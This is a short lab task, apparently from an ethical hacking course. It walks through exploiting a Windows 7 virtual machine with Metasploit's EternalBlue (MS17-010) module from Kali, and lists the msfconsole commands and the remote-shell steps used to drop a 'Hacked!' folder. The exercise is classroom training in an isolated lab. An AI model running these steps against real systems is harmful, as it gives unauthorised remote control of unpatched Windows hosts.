# Task: EternalBlue

## Step 1

* Turn on the pfSense, Kali, and Windows 7 virtual machines. 

## Step 2

* Make sure that the firewall is off in the Windows 7 machine. 

## Step 3

* In the Kali machine, locate the EternalBlue module in MetaSploit (introduced in EH-06) and use it to exploit the Windows 7 machine.

```
msfconsole
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS [Windows 7 IP] 
set LHOST [Kali IP]
show options
exploit
```

## Step 4

* When you have a remote shell, navigate to the desktop and create a directory called “Hacked!”

```
cd C:\Users
dir
cd john\desktop
mkdir Hacked!
dir
```